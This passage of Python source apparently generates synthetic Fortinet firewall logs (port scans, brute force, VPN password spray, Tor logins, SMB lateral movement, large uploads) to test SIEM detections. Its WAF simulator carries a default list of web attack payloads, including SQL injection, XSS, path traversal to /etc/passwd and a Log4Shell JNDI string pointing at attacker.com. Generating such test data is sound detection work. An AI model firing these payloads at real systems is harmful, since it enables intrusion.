    return _format_fortinet_cef(config, "0201008192", "utm", "webfilter", "warning", fields)


def _simulate_large_upload(config, src_ip, user, shost, domain=None, dst_ip=None,
                           dport=443, sent_bytes=None):
    """DNS precursor + large upload — returns list.

    dport/sent_bytes: a scenario's LARGE_EGRESS sends one 300-700 MB session on a non-web
    port (session_utils.scenario_exfil_shape); the default is the HTTPS upload.

    domain/dst_ip: pinned by an orchestrated scenario to the name it had
    Infoblox resolve and the address that answer carried, so this session
    lands on the host the victim actually looked up.
    """
    print(f"    - Fortinet Module simulating: Large upload from {src_ip}")
    forti_conf   = _get_config(config)
    exfil_dests  = config.get("exfiltration_destinations") or [{}]
    dest         = random.choice(exfil_dests)
    domain       = domain or dest.get("domain", "file-sharing-service.com")
    dst_ip       = (dst_ip or resolver.resolve_one(domain)
                    or rand_ip_from_network(ip_network(dest.get("ip_range", "154.53.224.0/24"), strict=False)))
    geo          = _ext_geo()
    sent_mb      = (sent_bytes // (1024 * 1024)) if sent_bytes else random.randint(100, 500)
    duration_s   = random.randint(300, 1800)
    https        = dport == 443

    logs = [_dns_precursor(config, src_ip, user, shost, domain, dst_ip)]

    fields = _base_traffic_fields(
        config, src_ip, shost, user, dst_ip, domain, "6", dport, "accept",
        duration_s=duration_s, dst_country=geo["country"],
        dst_city=geo["city"], dst_region=geo["region"]
    )
    fields.update({
        # "SSL", not "HTTPS": xdm.network.application_protocol comes from `app`, and the
        # Large Upload (HTTPS) alerts carry app_id 'ip,tcp,ssl' from an "SSL"
        # application, not "HTTPS". Real FortiOS App Control names generic TLS
        # "SSL"; the upload-specific signature stays in FTNTFGTapp.
        "app":              "SSL" if https else "unknown",
        "out":              sent_bytes or sent_mb * 1024 * 1024,
        "in":               random.randint(1000, 10000),
        "FTNTFGTapp":       "HTTPS.Upload" if https else "unknown",
        "FTNTFGTappid":     40569 if https else 0,
        "FTNTFGTappcat":    "Cloud.Storage" if https else "unscanned",
        "FTNTFGTapprisk":   "high",
        "FTNTFGTpolicyid":  forti_conf.get("file_share_policy_id", "10"),
        "FTNTFGTpolicyname": forti_conf.get("file_share_policy_name", "allow-file-sharing"),
        "FTNTFGTdstcountry": geo["country"],
        "FTNTFGTdstcity":   geo["city"],
        "requestClientApplication": random.choice(_BROWSER_UA),
        "msg":              f"Large outbound transfer {sent_mb}MB to {domain}",
    })
    logs.append(_format_fortinet_cef(config, "0000000013", "traffic", "forward", "warning", fields))
    return logs


def _simulate_port_scan(config, src_ip, user, shost):
    """Internal host performing port scan — multiple deny events (returns list)."""
    print(f"    - Fortinet Module simulating: Port scan from {src_ip}")
    forti_conf  = _get_config(config)
    dst_ip      = random.choice(config.get("internal_servers", ["10.0.10.50"]))
    lan_iface   = forti_conf.get("interface_lan", "port10")
    port_count  = random.randint(30, 80)
    ports       = random.sample(range(1, 1024), k=port_count)
    logs        = []

    for port in ports:
        fields = {
            "src":                      src_ip,
            "spt":                      random.randint(49152, 65535),
            "shost":                    shost,
            "suser":                    user,
            "dst":                      dst_ip,
            "dpt":                      port,
            "proto":                    "6",
            "act":                      "deny",
            "app":                      "UNKNOWN",
            "deviceInboundInterface":   lan_iface,
            "deviceOutboundInterface":  lan_iface,
            "FTNTFGTpolicyid":          "0",
            "FTNTFGTpolicyname":        "implicit-deny",
            "FTNTFGTsrccountry":        "Reserved",
            "FTNTFGTdstcountry":        "Reserved",
            "FTNTFGTduration":          0,
            "out":                      0,
            "in":                       0,
            "FTNTFGTsentpkt":           1,
            "FTNTFGTrcvdpkt":           0,
            "FTNTFGTosname":            random.choice(_SRC_OS_WINDOWS),
            "FTNTFGTsrcmac":            _random_mac(shost),
            "FTNTFGTservice":           _port_to_service(port),
            "FTNTFGTlogdesc":           "Forward traffic denied",
            "FTNTFGTsrcintfrole":       "lan",
            "FTNTFGTdstintfrole":       "lan",
            "externalId":               _session_id(),
            "outcome":                  "failed",
            "reason":                   "no-policy-match",
            "msg":                      f"Denied by forward policy check port {port}",
        }
        logs.append(_format_fortinet_cef(config, "0000000013", "traffic", "forward", "warning", fields))
    # 1-2 successful connections on open ports — attacker finds live services
    open_ports = random.sample([22, 80, 443, 445, 3389], k=random.randint(1, 2))
    for port in open_ports:
        success_fields = {
            "src":                      src_ip,
            "spt":                      random.randint(49152, 65535),
            "shost":                    shost,
            "suser":                    user,
            "dst":                      dst_ip,
            "dpt":                      port,
            "proto":                    "6",
            "act":                      "accept",
            "app":                      _port_to_service(port),
            "deviceInboundInterface":   lan_iface,
            "deviceOutboundInterface":  lan_iface,
            "FTNTFGTpolicyid":          "1",
            "FTNTFGTpolicyname":        "allow-internal",
            "FTNTFGTsrccountry":        "Reserved",
            "FTNTFGTdstcountry":        "Reserved",
            "FTNTFGTduration":          random.randint(5, 60),
            "out":                      random.randint(500, 5000),
            "in":                       random.randint(500, 5000),
            "FTNTFGTsentpkt":           random.randint(10, 100),
            "FTNTFGTrcvdpkt":           random.randint(10, 100),
            "FTNTFGTosname":            random.choice(_SRC_OS_WINDOWS),
            "FTNTFGTsrcmac":            _random_mac(shost),
            "FTNTFGTservice":           _port_to_service(port),
            "FTNTFGTlogdesc":           "Forward traffic accepted",
            "FTNTFGTsrcintfrole":       "lan",
            "FTNTFGTdstintfrole":       "lan",
            "externalId":               _session_id(),
            "outcome":                  "success",
            "reason":                   "policy-match",
            "msg":                      f"Accepted connection to port {port}",
        }
        logs.append(_format_fortinet_cef(config, "0000000013", "traffic", "forward", "notice", success_fields))
    return logs


def _simulate_waf_attack(config, src_ip, user, shost):
    """WAF HTTP constraint violation — utm:waf (Fortinet-specific).
    External attacker → internal web server (inbound via WAN)."""
    forti_conf   = _get_config(config)
    ext_ip       = _random_external_ip()
    geo          = _ext_geo()
    print(f"    - Fortinet Module simulating: WAF attack from {ext_ip}")
    dst_ip       = random.choice(config.get("internal_servers", ["172.16.200.55"]))
    payloads     = forti_conf.get("waf_attack_payloads", [
        "' OR 1=1--", "<script>alert(1)</script>",
        "../../../etc/passwd", "; DROP TABLE users;--",
        "{{7*7}}", "${jndi:ldap://attacker.com/a}",
    ])
    payload      = random.choice(payloads)
    waf_events   = ["waf-http-constraint", "waf-method-policy", "waf-address-policy",
                    "waf-url-policy", "waf-parameter-length"]
    constraint   = random.choice(["url-param-num", "max-url-param-length", "illegal-http-method",
                                   "hostname-check", "max-cookie-name-length"])
    client_app   = random.choice(_SUSPICIOUS_UA)
    wan_iface    = forti_conf.get("interface_wan", "port1")

    fields = {
        "src":                      ext_ip,
        "spt":                      random.randint(1024, 65535),
        "dst":                      dst_ip,
        # No resolved hostname for an IPS target — omit rather than echo the IP
        # (see the dhost note in _base_traffic_fields).
        "dhost":                    None,
        "dpt":                      random.choice([80, 443, 8080, 8443]),
        "proto":                    "6",
        "act":                      "blocked",
        "FTNTFGTutmaction":         "blocked",
        "app":                      "HTTP",
        "deviceInboundInterface":   wan_iface,
        "deviceOutboundInterface":  forti_conf.get("interface_lan", "port10"),
        "FTNTFGTpolicyid":          forti_conf.get("waf_policy_id", "15"),
        "FTNTFGTpolicyname":        forti_conf.get("waf_policy_name", "web-server-policy"),
        "FTNTFGTprofile":           forti_conf.get("waf_profile", "default-waf"),
        "FTNTFGTlogdesc":           "WAF constraint violation",
        "FTNTFGTeventtype":         random.choice(waf_events),
        "FTNTFGTconstraint":        constraint,
        "FTNTFGTseverity":          random.choice(["medium", "high"]),
        "FTNTFGTCRlevel":           "medium",
        "FTNTFGTduration":          0,
        "request":                  f"http://{dst_ip}/search.php?q={payload}",
        "FTNTFGThttpmethod":        random.choice(["GET", "POST", "PUT"]),
        "requestClientApplication": client_app,
        "FTNTFGTsrccountry":        geo["country"],
        "FTNTFGTsrccity":           geo["city"],
        "FTNTFGTsrcregion":         geo["region"],
        "FTNTFGTdstcountry":        "Reserved",
        "FTNTFGTservice":           "HTTP",
        "FTNTFGTsrcintfrole":       "wan",
        "FTNTFGTdstintfrole":       "lan",
        "out":                      random.randint(200, 2000),
        "in":                       random.randint(100, 2000),
        "FTNTFGTsentpkt":           random.randint(1, 5),
        "FTNTFGTrcvdpkt":           random.randint(0, 3),
        "externalId":               _session_id(),
        "outcome":                  "failed",
        "msg":                      f"WAF constraint violation: {constraint}",
    }
    return _format_fortinet_cef(config, "0930022816", "utm", "waf", "warning", fields)


def _simulate_auth_brute_force(config):
    """
    Admin console brute force — repeated failed event:system logins.
    Returns list of log strings.
    """
    print(f"    - Fortinet Module simulating: Admin brute force")
    forti_conf  = _get_config(config)
    admin_users = forti_conf.get("admin_users", ["admin", "root"])
    mgmt_ip     = forti_conf.get("management_ip", "10.0.30.14")
    attacker_ip = _random_external_ip()
    target_user = random.choice(admin_users)
    attempt_cnt = random.randint(20, 50)
    logs        = []

    for _ in range(attempt_cnt):
        fields = {
            "FTNTFGTlogdesc": "Admin login failed",
            "duser":         target_user,
            "src":           attacker_ip,
            "dst":           mgmt_ip,
            "act":           "login",
            "outcome":       "failed",
            "reason":        random.choice(["name_invalid", "passwd_invalid", "two-factor-auth-failed"]),
            "FTNTFGTmethod": random.choice(["https", "ssh"]),
            "sproc":         f"https({attacker_ip})",
            "FTNTFGTsrccountry": random.choice(_EXT_LOCATIONS)["country"],
            "msg":           f"Administrator {target_user} login failed from https({attacker_ip})",
        }
        logs.append(_format_fortinet_cef(config, "0100032002", "event", "system", "alert", fields))
    # Final success — attacker found valid credentials; triggers XSIAM brute-force detection
    success_fields = {
        "FTNTFGTlogdesc":  "Admin login successful",
        "duser":           target_user,
        "src":             attacker_ip,
        "dst":             mgmt_ip,
        "act":             "login",
        "outcome":         "success",
        "FTNTFGTmethod":   "https",
        "FTNTFGTduration": 0,
        "sproc":           f"https({attacker_ip})",
        "FTNTFGTsrccountry": random.choice(_EXT_LOCATIONS)["country"],
        "msg":             f"Administrator {target_user} login successful from https({attacker_ip})",
    }
    logs.append(_format_fortinet_cef(config, "0100032001", "event", "system", "notice", success_fields))
    return logs


def _simulate_vpn_brute_force(config, session_context=None):
    """ONE real user's SSL-VPN account hammered from one IP — XSIAM "VPN login
    Brute-Force attempt": "A user account failed to log in to a VPN service multiple
    times in a short time period." Identity Analytics, test period 1 hour.

    REBUILT 2026-09-17. The previous version was a PASSWORD SPRAY mislabelled as brute
    force: it cycled 10 usernames so each got only 1-4 failures, and half of them
    (admin, test, vpnuser, service) are not real identities. Every username also
    reached XSIAM as EXAMPLECORP\\user, which collapses all VPN users into one identity
    (see _format_fortinet_cef). The spray shape now lives in _simulate_vpn_password_spray.

    Now: one real user from the session, 12-25 failures from one attacker IP inside a
    6-12 minute window, then 50% of the time a success ("Successful VPN Login Brute
    Force" variation). The attacker IP comes from the AMBIENT external pool — countries
    already in the org baseline — so this cannot burn the new-country detector, and its
    country label is the IP's real country.
    """
    print("    - Fortinet Module simulating: VPN brute force (single account)")
    forti_conf  = _get_config(config)
    gw_ip       = forti_conf.get("vpn_gateway_ip", "203.0.113.20")
    user_info   = get_random_user(session_context, preferred_device_type="workstation") if session_context else None
    user        = user_info["username"] if user_info else "jsmith"
    attacker_ip = _random_external_ip()
    country     = ip_country(attacker_ip, config)[1] or "Reserved"
    n_fail      = random.randint(12, 25)
    now         = time.time()
    t           = now - random.randint(360, 720)
    logs        = []

    def _evt(ts, success):
        f = {
            "src": attacker_ip, "dst": gw_ip, "dpt": 443, "proto": "6",
            "suser": user, "FTNTFGTxauthuser": user, "FTNTFGTxauthgroup": "VPN_Users",
            "FTNTFGTtunneltype": "ssl-vpn", "FTNTFGTremotegw": attacker_ip,
            "FTNTFGTvpntunnel": "SSL-VPN-Tunnel", "FTNTFGTduration": 0,
            "FTNTFGTsrccountry": country,
            "FTNTFGTeventtime": int(ts * 1_000_000_000),
            "externalId": _session_id(),
        }
        if success:
            ip = f"10.212.134.{random.randint(100, 200)}"
            f.update({"act": "tunnel-up", "outcome": "success",
                      "FTNTFGTlogdesc": "SSL VPN tunnel up",
                      "FTNTFGTtunnelid": random.randint(100000, 999999),
                      "FTNTFGTtunnelip": ip, "FTNTFGTassignip": ip,
                      "msg": "SSL tunnel established"})
            return _format_fortinet_cef(config, "0101039424", "event", "vpn", "notice", f)
        f.update({"act": "ssl-login-fail", "outcome": "failed",
                  "reason": "sslvpn_login_permission_denied",
                  "FTNTFGTlogdesc": "SSL VPN login fail",
                  "msg": f"SSL VPN login failed for user {user}"})
        return _format_fortinet_cef(config, "0101039426", "event", "vpn", "warning", f)

    step = (now - t) / (n_fail + 1)
    for _ in range(n_fail):
        t += step * random.uniform(0.6, 1.4)
        logs.append(_evt(min(t, now - 1), success=False))
    if random.random() < 0.5:
        logs.append(_evt(now, success=True))
    return logs


def _simulate_vpn_password_spray(config, session_context=None):
    """One IP trying ONE or two passwords against MANY real accounts — XSIAM "VPN Login
    Password Spray".

    This is the shape the old _simulate_vpn_brute_force actually produced, rebuilt with
    REAL session usernames (it used placeholders like admin/test/vpnuser) and bare VPN
    identities. 15-40 distinct users, 1-2 failures each, from one ambient-pool IP over
    10-30 minutes.
    """
    print("    - Fortinet Module simulating: VPN password spray")
    forti_conf  = _get_config(config)
    gw_ip       = forti_conf.get("vpn_gateway_ip", "203.0.113.20")
    attacker_ip = _random_external_ip()
    country     = ip_country(attacker_ip, config)[1] or "Reserved"
    users = set()
    for _ in range(200):
        if len(users) >= random.randint(15, 40):
            break
        ui = get_random_user(session_context, preferred_device_type="workstation") if session_context else None
        users.add(ui["username"] if ui else f"user{random.randint(1, 500)}")
    now  = time.time()
    span = random.randint(600, 1800)
    logs = []
    for u in users:
        for _ in range(random.randint(1, 2)):
            ts = now - random.randint(0, span)
            f = {
                "src": attacker_ip, "dst": gw_ip, "dpt": 443, "proto": "6",
                "suser": u, "FTNTFGTxauthuser": u, "FTNTFGTxauthgroup": "VPN_Users",
                "FTNTFGTtunneltype": "ssl-vpn", "FTNTFGTremotegw": attacker_ip,
                "FTNTFGTvpntunnel": "SSL-VPN-Tunnel", "FTNTFGTduration": 0,
                "FTNTFGTsrccountry": country,
                "FTNTFGTeventtime": int(ts * 1_000_000_000),
                "externalId": _session_id(),
                "act": "ssl-login-fail", "outcome": "failed",
                "reason": "sslvpn_login_permission_denied",
                "FTNTFGTlogdesc": "SSL VPN login fail",
                "msg": f"SSL VPN login failed for user {u}",
            }
            logs.append(_format_fortinet_cef(config, "0101039426", "event", "vpn", "warning", f))
    return logs


def _simulate_vpn_impossible_travel(config, session_context=None):
    """Same user, two SUCCESSFUL SSL-VPN tunnels from two continents minutes apart —
    XSIAM "Impossible traveler - VPN": "A user connected to a VPN service from
    multiple remote countries in a short period of time". Test period 3 hours.

    REBUILT 2026-09-17. The previous version:
      * was built on a failed-then-succeeded premise the detector does not describe —
        it keys on CONNECTIONS from multiple countries;
      * labelled 175.45.176.10 (a North Korean netblock) as "China", and FortiGate's
        XIF records the TEXT label as the country;
      * used a fixed "benign" IP that was not the user's own home IP;
      * and, like every FortiGate VPN event, reached XSIAM as EXAMPLECORP\\user.
    Now the first tunnel is from the user's stable home IP and the second from a
    home-pool range on a DIFFERENT continent (session_utils.impossible_travel_ips),
    8-20 minutes later, each labelled with its real country. Both countries are already
    in the org baseline, so this adds ZERO new countries.
    """
    print("    - Fortinet Module simulating: VPN impossible travel (two continents)")
    forti_conf = _get_config(config)
    gw_ip      = forti_conf.get("vpn_gateway_ip", "203.0.113.20")
    user_info  = get_random_user(session_context, preferred_device_type="workstation") if session_context else None
    user       = user_info["username"] if user_info else "jsmith"
    ip1, _, ip2, _ = impossible_travel_ips(vpn_username(user), config)
    now  = time.time()
    logs = []
    for ip, ts in ((ip1, now - random.randint(8, 20) * 60), (ip2, now)):
        assign = f"10.212.134.{random.randint(100, 200)}"
        f = {
            "src": ip, "dst": gw_ip, "dpt": 443, "proto": "6",
            "suser": user, "FTNTFGTxauthuser": user, "FTNTFGTxauthgroup": "VPN_Users",
            "FTNTFGTtunneltype": "ssl-vpn", "FTNTFGTvpntunnel": "SSL-VPN-Tunnel",
            "FTNTFGTremotegw": ip,
            "FTNTFGTsrccountry": ip_country(ip, config)[1] or "Reserved",
            "FTNTFGTduration": 0,
            "FTNTFGTeventtime": int(ts * 1_000_000_000),
            "externalId": _session_id(),
            "act": "tunnel-up", "outcome": "success",
            "FTNTFGTlogdesc": "SSL VPN tunnel up",
            "FTNTFGTtunnelid": random.randint(100000, 999999),
            "FTNTFGTtunnelip": assign, "FTNTFGTassignip": assign,
            "msg": "SSL tunnel established",
        }
        logs.append(_format_fortinet_cef(config, "0101039424", "event", "vpn", "notice", f))
    return logs


def _simulate_vpn_tor_login(config, session_context=None):
    """Full conversation: TLS handshake + tunnel-up + post-auth internal activity from VPN pool.

    Triggers XSIAM: Suspicious VPN Login / TOR-based Access analytics detection.
    Returns list of log strings (3+ events).
    """
    print("    - Fortinet Module simulating: VPN Login from TOR Exit Node (full conversation)")
    forti_conf = _get_config(config)
    gw_ip      = forti_conf.get("vpn_gateway_ip", "203.0.113.20")
    # DO NOT "FIX" THIS BACK to random.choice(config['tor_exit_nodes']).
    # Probing the full live exit-node list through the tenant
    # resolved them to 55 DISTINCT COUNTRIES with a rotating long tail
    # (Seychelles, Belize, Nicaragua, Panama, Peru ...).  As the SOURCE IP of a
    # successful VPN login that tail kept marking reserve countries "already
    # seen", permanently silencing the analytic "First successful VPN access
    # from a country in organization".  tor_vpn_ip() restricts the pool to the
    # 182 probed /16 prefixes that resolve ONLY to the genuine Tor-heavy
    # countries (US/DE/NL/FR/RO) — still 930 live nodes, so the HIGH-severity
    # "A Successful VPN connection from TOR" analytic is unaffected.
    tor_ip     = tor_vpn_ip(config, default=_random_external_ip())

    if session_context:
        user_info = get_random_user(session_context, preferred_device_type="workstation")
        user      = user_info["username"] if user_info else "jsmith"
    else:
        umap = (forti_conf.get("user_ip_map") or config.get('shared_user_ip_map', {}))
        user = random.choice(list(umap.keys())) if umap else "jsmith"

    vpn_pool   = forti_conf.get("vpn_pool", "10.212.134.0/24")
    vpn_inside = rand_ip_from_network(ip_network(vpn_pool, strict=False))
    tunnel_id  = random.randint(100000, 999999)
    logs       = []

    # Log 1: TLS handshake (Tor IP → gateway:443)
    tls_fields = _base_traffic_fields(
        config, tor_ip, None, user, gw_ip, None, "6", 443, "accept",
        duration_s=1, dst_country="Reserved"
    )
    tls_fields.update({
        "app": "SSL", "FTNTFGTapp": "SSL", "FTNTFGTappid": 15897,
        "FTNTFGTsrccountry": "Unknown", "FTNTFGTsrccity": "Unknown",
        "msg": f"TLS handshake from Tor IP {tor_ip}",
    })
    logs.append(_format_fortinet_cef(config, "0000000013", "traffic", "forward", "notice", tls_fields))

    # Log 2: VPN tunnel-up
    vpn_fields = {
        "src": tor_ip, "dst": gw_ip, "dpt": 443, "proto": "6",
        "suser": user, "FTNTFGTxauthuser": user,
        "FTNTFGTxauthgroup": "VPN_Users",
        "FTNTFGTtunnelid": tunnel_id, "FTNTFGTtunneltype": "ssl-vpn",
        "FTNTFGTtunnelip": vpn_inside, "FTNTFGTassignip": vpn_inside,
        "FTNTFGTremotegw": tor_ip, "FTNTFGTvpntunnel": "SSL-VPN-Tunnel",
        "FTNTFGTsrccountry": "Unknown", "FTNTFGTsrccity": "Unknown",
        "FTNTFGTsrcregion": "Unknown",
        "FTNTFGTduration": 0, "externalId": _session_id(),
        "act": "tunnel-up", "outcome": "success",
        "FTNTFGTlogdesc": "SSL VPN tunnel up",
        "msg": "SSL tunnel established",
    }
    logs.append(_format_fortinet_cef(config, "0101039424", "event", "vpn", "notice", vpn_fields))

    # Logs 3+: Post-auth internal activity from VPN pool IP
    servers = config.get("internal_servers", ["10.0.10.50"])
    lan_iface = forti_conf.get("interface_lan", "port10")
    post_auth_actions = [
        {"app": "SMB", "port": 445, "appid": 16102, "cat": "File.Sharing"},
        {"app": "RDP", "port": 3389, "appid": 16100, "cat": "Remote.Access"},
        {"app": "HTTPS", "port": 443, "appid": 40568, "cat": "Web.Client"},
        {"app": "SSH", "port": 22, "appid": 15897, "cat": "Remote.Access"},
    ]
    for action in random.sample(post_auth_actions, k=random.randint(1, 3)):
        dst_ip = random.choice(servers)
        pa_fields = {
            "src": vpn_inside, "spt": random.randint(49152, 65535),
            "suser": user, "dst": dst_ip, "dpt": action["port"],
            "proto": "6", "act": "accept",
            "app": action["app"], "FTNTFGTapp": action["app"],
            "FTNTFGTappid": action["appid"], "FTNTFGTappcat": action["cat"],
            "deviceInboundInterface": lan_iface,
            "deviceOutboundInterface": lan_iface,
            "FTNTFGTpolicyid": forti_conf.get("default_policy_id", "1"),
            "FTNTFGTpolicyname": forti_conf.get("default_policy_name", "allow-outbound"),
            "FTNTFGTsrccountry": "Reserved", "FTNTFGTdstcountry": "Reserved",
            "FTNTFGTduration": random.randint(5, 300),
            "out": random.randint(1000, 50000), "in": random.randint(1000, 100000),
            "FTNTFGTsentpkt": random.randint(5, 50),
            "FTNTFGTrcvdpkt": random.randint(10, 100),
            "FTNTFGTlogdesc": "Forward traffic",
            "FTNTFGTsrcintfrole": "lan", "FTNTFGTdstintfrole": "lan",
            "externalId": _session_id(), "outcome": "success",
            "msg": f"Post-auth {action['app']} from VPN pool {vpn_inside} -> {dst_ip}:{action['port']}",
        }
        logs.append(_format_fortinet_cef(config, "0000000013", "traffic", "forward", "notice", pa_fields))

    return logs


def _simulate_smb_new_host_lateral(config, src_ip, user, shost, session_context=None):
    """SMB connections from one internal workstation to multiple unfamiliar internal hosts.

    Generates 5–10 traffic accept events on TCP/445 to DIFFERENT internal destinations.
    Both interfaces are the LAN interface (internal east-west). The breadth of distinct
    SMB targets from a single source is the XSIAM UEBA detection signal.

    Returns list of CEF log strings.
    """
    print(f"    - Fortinet Module simulating: SMB New-Host Lateral from {src_ip}")
    forti_conf = _get_config(config)
    lan_iface  = forti_conf.get("interface_lan", "port10")
    n_hosts    = random.randint(5, 10)

    dest_ips = set()
    if session_context:
        for _ in range(30):
            peer = get_random_user(session_context, preferred_device_type="workstation")
            if peer and peer.get("ip") and peer["ip"] != src_ip:
                dest_ips.add(peer["ip"])
            if len(dest_ips) >= n_hosts:
                break
    while len(dest_ips) < n_hosts:
        internal_nets = config.get("internal_networks", ["192.168.1.0/24"])
        try:
            host = rand_ip_from_network(ip_network(random.choice(internal_nets), strict=False))
            if host != src_ip:
                dest_ips.add(host)
        except (AddressValueError, ValueError, IndexError):
            pass

    logs = []
    for dst_ip in list(dest_ips)[:n_hosts]:
        duration_s = random.randint(5, 120)
        fields = {
            "src":                     src_ip,
            "spt":                     random.randint(49152, 65535),
            "shost":                   shost,
            "suser":                   user,
            "dst":                     dst_ip,
            "dpt":                     445,
            "proto":                   "6",
            "app":                     "SMB",
            "act":                     "accept",
            "deviceInboundInterface":  lan_iface,
            "deviceOutboundInterface": lan_iface,
            "FTNTFGTpolicyid":         forti_conf.get("default_policy_id", "1"),
            "FTNTFGTpolicyname":       "Allow_Internal_SMB",
            "FTNTFGTsrccountry":       "Reserved",
            "FTNTFGTdstcountry":       "Reserved",
            "FTNTFGTduration":         duration_s,
            "out":                     random.randint(200, 5000),
            "in":                      random.randint(2000, 50000),
            "FTNTFGTsentpkt":          random.randint(2, 20),
            "FTNTFGTrcvdpkt":          random.randint(5, 50),
            "FTNTFGTosname":           random.choice(_SRC_OS_WINDOWS),
            "FTNTFGTsrcmac":           _random_mac(shost),
            "FTNTFGTservice":          "SMB",
            "FTNTFGTlogdesc":          "Forward traffic",
            "FTNTFGTsrcintfrole":      "lan",
            "FTNTFGTdstintfrole":      "lan",
            "externalId":              _session_id(),
            "outcome":                 "success",
            "msg":                     f"SMB connection to new host {src_ip} -> {dst_ip}:445",
        }
        logs.append(_format_fortinet_cef(config, "0000000013", "traffic", "forward", "notice", fields))
    return logs


def _simulate_smb_rare_file_transfer(config, src_ip, user, shost):
    """Large SMB file transfer (100 MB – 1 GB) between internal hosts — data staging signal.

    A single long-duration SMB/445 session with anomalously large 'out' (sent) bytes.
    Both interfaces are LAN. The large data volume on an internal SMB session is the
    XSIAM UEBA detection signal (bulk copy from sensitive share).

    Returns single CEF log string.
    """
    print(f"    - Fortinet Module simulating: SMB Rare File Transfer from {src_ip}")
    forti_conf       = _get_config(config)
    lan_iface        = forti_conf.get("interface_lan", "port10")
    try:
        from modules.session_utils import rare_known_host
    except ImportError:
        from session_utils import rare_known_host
    # A live workstation in another subnet: rare_internal_host() addresses were never
    # seen anywhere, so they have no baseline for Rare SMB/RDP to compare against.
    dst_ip     = rare_known_host(config, exclude=(src_ip,), avoid_subnet_of=src_ip)   # rarely-receiving host, not hot pool
    file_size  = random.randint(104_857_600, 1_073_741_824)  # 100 MB – 1 GB
    duration_s = random.randint(120, 900)

    fields = {
        "src":                     src_ip,
        "spt":                     random.randint(49152, 65535),
        "shost":                   shost,
        "suser":                   user,
        "dst":                     dst_ip,
        "dpt":                     445,
        "proto":                   "6",
        "app":                     "SMB",
        "act":                     "accept",
        "deviceInboundInterface":  lan_iface,
        "deviceOutboundInterface": lan_iface,
        "FTNTFGTpolicyid":         forti_conf.get("default_policy_id", "1"),
        "FTNTFGTpolicyname":       "Allow_Internal_SMB",
        "FTNTFGTsrccountry":       "Reserved",
        "FTNTFGTdstcountry":       "Reserved",
        "FTNTFGTduration":         duration_s,
        "out":                     file_size,  # large read from file share = staging
        "in":                      random.randint(1000, 50000),
        "FTNTFGTsentpkt":          random.randint(100000, 1000000),
        "FTNTFGTrcvdpkt":          random.randint(1000, 50000),
        "FTNTFGTosname":           random.choice(_SRC_OS_WINDOWS),
        "FTNTFGTsrcmac":           _random_mac(shost),
        "FTNTFGTservice":          "SMB",
        "FTNTFGTlogdesc":          "Forward traffic",
        "FTNTFGTsrcintfrole":      "lan",
        "FTNTFGTdstintfrole":      "lan",
        "externalId":              _session_id(),
        "outcome":                 "success",
        "msg":                     f"Large SMB transfer {file_size // (1024 * 1024)}MB: {src_ip} -> {dst_ip}:445",
    }
    return _format_fortinet_cef(config, "0000000013", "traffic", "forward", "notice", fields)


def _simulate_smb_share_enumeration(config, src_ip, user, shost):
    """Rapid TCP/445 connections to many different internal hosts — share scanning.

    15–40 short-duration accept events on SMB/445 to distinct internal destinations.
    The source explores the network for accessible shares. XSIAM detects the
    high-volume SMB connection pattern from one workstation to many new targets.

    Returns list of CEF log strings.
    """
    print(f"    - Fortinet Module simulating: SMB Share Enumeration from {src_ip}")
    forti_conf    = _get_config(config)
    lan_iface     = forti_conf.get("interface_lan", "port10")
    n_targets     = random.randint(15, 40)
    internal_nets = config.get("internal_networks", ["192.168.1.0/24"])

    target_ips = set()
    while len(target_ips) < n_targets:
        try:
            host = rand_ip_from_network(ip_network(random.choice(internal_nets), strict=False))
            if host != src_ip:
                target_ips.add(host)
        except (AddressValueError, ValueError, IndexError):
            pass

    logs = []
    for dst_ip in list(target_ips)[:n_targets]:
        fields = {
            "src":                     src_ip,
            "spt":                     random.randint(49152, 65535),
            "shost":                   shost,
            "suser":                   user,
            "dst":                     dst_ip,
            "dpt":                     445,
            "proto":                   "6",
            "app":                     "SMB",
            "act":                     "accept",  # Allow — volume is detection signal
            "deviceInboundInterface":  lan_iface,
            "deviceOutboundInterface": lan_iface,
            "FTNTFGTpolicyid":         forti_conf.get("default_policy_id", "1"),
            "FTNTFGTpolicyname":       "Allow_Internal_SMB",
            "FTNTFGTsrccountry":       "Reserved",
            "FTNTFGTdstcountry":       "Reserved",
            "FTNTFGTduration":         0,
            "out":                     random.randint(40, 200),
            "in":                      random.randint(40, 200),
            "FTNTFGTsentpkt":          1,
            "FTNTFGTrcvdpkt":          0,
            "FTNTFGTosname":           random.choice(_SRC_OS_WINDOWS),
            "FTNTFGTsrcmac":           _random_mac(shost),
            "FTNTFGTservice":          "SMB",
            "FTNTFGTlogdesc":          "Forward traffic",
            "FTNTFGTsrcintfrole":      "lan",
            "FTNTFGTdstintfrole":      "lan",
            "externalId":              _session_id(),
            "outcome":                 "success",
            "msg":                     f"SMB probe {src_ip} -> {dst_ip}:445 (share enumeration)",
        }
        logs.append(_format_fortinet_cef(config, "0000000013", "traffic", "forward", "notice", fields))
    return logs


def _simulate_lateral_movement(config, src_ip, user, shost):
    """
    East-west traffic from one internal host to multiple internal servers.
    Returns list of log strings.
    """
    print(f"    - Fortinet Module simulating: Lateral movement from {src_ip}")
    forti_conf   = _get_config(config)
    servers      = config.get("internal_servers", ["10.0.10.50", "10.0.10.51", "10.0.10.52"])
    targets      = random.sample(servers, k=min(random.randint(3, 6), len(servers)))
    lateral_port = random.choice([445, 22, 3389, 5985, 1433, 8080])
    lan_iface    = forti_conf.get("interface_lan", "port10")
    logs         = []

    for dst_ip in targets:
        act   = random.choices(["accept", "deny"], weights=[70, 30])[0]
        fields = {
            "src":                      src_ip,
            "spt":                      random.randint(49152, 65535),
            "shost":                    shost,
            "suser":                    user,
            "dst":                      dst_ip,
            "dpt":                      lateral_port,
            "proto":                    "6",
            "act":                      act,
            "app":                      {445: "SMB", 22: "SSH", 3389: "RDP",
                                         5985: "WinRM", 1433: "MSSQL", 8080: "HTTP"}.get(lateral_port, "TCP"),
            "deviceInboundInterface":   lan_iface,
            "deviceOutboundInterface":  lan_iface,
            "FTNTFGTpolicyid":          forti_conf.get("default_policy_id", "1"),
            "FTNTFGTpolicyname":        forti_conf.get("default_policy_name", "allow-outbound"),
            "FTNTFGTsrccountry":        "Reserved",
            "FTNTFGTdstcountry":        "Reserved",
            "FTNTFGTduration":          random.randint(0, 30),
            "out":                      random.randint(1000, 50000),
            "in":                       random.randint(500, 20000),
            "FTNTFGTsentpkt":           random.randint(5, 50),
            "FTNTFGTrcvdpkt":           random.randint(3, 30),
            "FTNTFGTosname":            random.choice(_SRC_OS_WINDOWS),
            "FTNTFGTsrcmac":            _random_mac(shost),
            "FTNTFGTservice":           _port_to_service(lateral_port),
